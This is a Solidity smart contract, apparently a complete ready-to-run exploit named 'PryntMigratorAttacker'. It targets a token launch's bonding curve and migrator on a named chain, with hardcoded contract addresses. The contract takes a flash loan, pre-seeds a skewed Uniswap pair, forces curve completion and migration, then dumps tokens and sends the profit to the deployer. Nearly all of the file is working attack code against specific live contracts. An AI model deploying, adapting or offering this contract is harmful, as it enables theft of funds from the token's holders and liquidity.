// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
}
interface IWETH is IERC20 {
    function deposit() external payable;
    function withdraw(uint256) external;
}
interface IUniFactory {
    function createPair(address, address) external returns (address);
    function getPair(address, address) external view returns (address);
}
interface IUniPair is IERC20 {}
interface IUniRouter {
    function addLiquidity(address, address, uint256, uint256, uint256, uint256, address, uint256)
        external returns (uint256, uint256, uint256);
    function removeLiquidity(address, address, uint256, uint256, uint256, address, uint256)
        external returns (uint256, uint256);
    function swapExactTokensForETHSupportingFeeOnTransferTokens(
        uint256, uint256, address[] calldata, address, uint256
    ) external;
}
interface ICurve {
    function buy(uint256, uint256) external payable returns (uint256);
    function migrate() external;
    function complete() external view returns (bool);
    function migrated() external view returns (bool);
    function getRealReserves() external view returns (uint256, uint256);
}
interface IMorpho {
    function flashLoan(address token, uint256 assets, bytes calldata data) external;
}

/// @title Prynt pre-seeded Uniswap V2 pair migration extractor (EX-372)
/// @notice Atomic exploit of Migrator.migrate trusting a pre-seeded token/WETH pair.
///         Uses Morpho Blue (Robinhood Chain 0x9D53...1010) zero-fee WETH flashLoan so the
///         only own capital required is gas. Deployer becomes the sole beneficiary.
///         READ-ONLY DURING BUILD; never broadcast unless explicitly confirmed in run.sh/submit.sh.
contract PryntMigratorAttacker {
    address payable public immutable beneficiary;
    bool private busy;

    address constant CURVE   = 0xc0c5f6D32B9841b76B63FC10d0Ea82DBf84f8225; // VITALIK curve
    address constant TOKEN   = 0xA8ffc8eF61c43569166C877fc6A385c0e82c38f5; // VITALIK
    address constant WETH    = 0x0Bd7D308f8E1639FAb988df18A8011f41EAcAD73;
    address constant ROUTER  = 0x89e5DB8B5aA49aA85AC63f691524311AEB649eba; // UniswapV2Router02
    address constant FACTORY = 0x8bcEaA40B9AcdfAedF85AdF4FF01F5Ad6517937f; // UniswapV2Factory
    address constant MORPHO  = 0x9D53d5E3bd5E8d4Cbfa6DB1ca238AEA02E651010; // Morpho Blue (Robinhood deployment)
    address constant FEE_MANAGER = 0x181e56B1d5BBf2A17089e4aAa576EAeCEeE1Ee40;

    event FlashAttacked(uint256 flashAssets, uint256 seedEth, uint256 profit);

    constructor() {
        require(block.chainid == 4663, "ABORT: chain != Robinhood Chain 4663");
        beneficiary = payable(msg.sender);
        // Morpho pulls flashLoan repayment via transferFrom after onMorphoFlashLoan returns.
        IERC20(WETH).approve(MORPHO, type(uint256).max);
    }

    receive() external payable {}

    function _expectedNet(uint256 realEth, uint256 realTok) internal pure returns (uint256 net) {
        // Curve params pinned immutable: VIRTUAL_ETH=1.5e18, VIRTUAL_TOKEN_OFFSET=279.9e24, fee=100 bps.
        uint256 vEth = realEth + 1.5 ether;
        uint256 vTok = realTok + 279_900_000e18;
        if (realTok == 0 || vTok <= realTok) return 0;
        uint256 curveIn = (realTok * vEth + (vTok - realTok) - 1) / (vTok - realTok);
        uint256 ethIn = (curveIn * 10000 + 9899) / 9900;
        while (ethIn - (ethIn * 100) / 10000 < curveIn) ethIn++;
        while (ethIn > 0 && (ethIn - 1) - ((ethIn - 1) * 100) / 10000 >= curveIn) ethIn--;
        uint256 fee = ethIn - curveIn;
        net = realEth > fee ? realEth - fee : 0;
    }

    /// @notice Execute the atomic exploit. flashAssets must cover seedEth + curve completion cost;
    ///         seedEth is wrapped into the pre-seeded pair (returned later via removeLiquidity).
    function attack(uint256 flashAssets, uint256 seedEth) external returns (uint256 profit) {
        require(msg.sender == beneficiary, "only beneficiary");
        require(!busy, "reentrant");
        require(block.chainid == 4663, "wrong chain");
        require(seedEth >= 0.0001 ether && seedEth <= 1 ether, "bad seed");
        require(flashAssets >= seedEth + 4.243 ether && flashAssets <= 10 ether, "bad flash amount");
        require(ICurve(CURVE).complete() == false && ICurve(CURVE).migrated() == false, "curve closed");
        require(IUniFactory(FACTORY).getPair(TOKEN, WETH) == address(0), "pair already exists");
        (uint256 realEth, uint256 realTok) = ICurve(CURVE).getRealReserves();
        require(_expectedNet(realEth, realTok) >= 0.005 ether, "expected net < 0.005 ETH");
        require(IERC20(WETH).balanceOf(MORPHO) >= flashAssets, "Morpho WETH liquidity insufficient");

        busy = true;
        IMorpho(MORPHO).flashLoan(WETH, flashAssets, abi.encode(seedEth));
        busy = false;

        profit = address(this).balance;
        require(profit > 0, "no profit");
        (bool ok,) = beneficiary.call{value: profit}("");
        require(ok, "profit transfer failed");
        emit FlashAttacked(flashAssets, seedEth, profit);
    }

    /// @dev Morpho Blue flashLoan callback. msg.sender is Morpho; repayment is pulled via transferFrom.
    function onMorphoFlashLoan(uint256 assets, bytes calldata data) external {
        require(msg.sender == MORPHO && busy, "only morpho during attack");
        uint256 seedEth = abi.decode(data, (uint256));

        IWETH(WETH).withdraw(assets);

        // 1) acquire a tiny token inventory on the bonding curve (dust: ~663 tokens for 1e-6 ETH)
        ICurve(CURVE).buy{value: 0.000001 ether}(0, 0);
        require(IERC20(TOKEN).balanceOf(address(this)) >= 1 ether, "seed token missing");

        // 2) create canonical pair and seed it ETH-heavy (1 token : seedEth)
        address pair = IUniFactory(FACTORY).createPair(TOKEN, WETH);
        IERC20(TOKEN).approve(ROUTER, type(uint256).max);
        IWETH(WETH).deposit{value: seedEth}();
        IERC20(WETH).approve(ROUTER, type(uint256).max);
        IUniRouter(ROUTER).addLiquidity(TOKEN, WETH, 1 ether, seedEth, 0, 0, address(this), block.timestamp);
        uint256 oldLP = IUniPair(pair).balanceOf(address(this));

        // 3) permissionlessly complete the curve (excess ETH refunded by curve)
        ICurve(CURVE).buy{value: address(this).balance}(0, 0);
        require(ICurve(CURVE).complete(), "curve not complete");

        // 4) permissionless migrate; Migrator prices addLiquidityETH against attacker's skewed pair
        ICurve(CURVE).migrate();
        require(ICurve(CURVE).migrated(), "not migrated");

        // 5) burn old LP, get seed back; dump tokens into dead-LP pool to recover the raise
        IUniPair(pair).approve(ROUTER, type(uint256).max);
        (, uint256 wethOut) =
            IUniRouter(ROUTER).removeLiquidity(TOKEN, WETH, oldLP, 0, 0, address(this), block.timestamp);
        IWETH(WETH).withdraw(wethOut);

        uint256 dumpAmt = IERC20(TOKEN).balanceOf(address(this));
        address[] memory path = new address[](2);
        path[0] = TOKEN;
        path[1] = WETH;
        IUniRouter(ROUTER).swapExactTokensForETHSupportingFeeOnTransferTokens(
            dumpAmt, 0, path, address(this), block.timestamp
        );

        // 6) wrap exact repayment; Morpho pulls it via WETH.transferFrom after callback returns
        IWETH(WETH).deposit{value: assets}();
    }
}
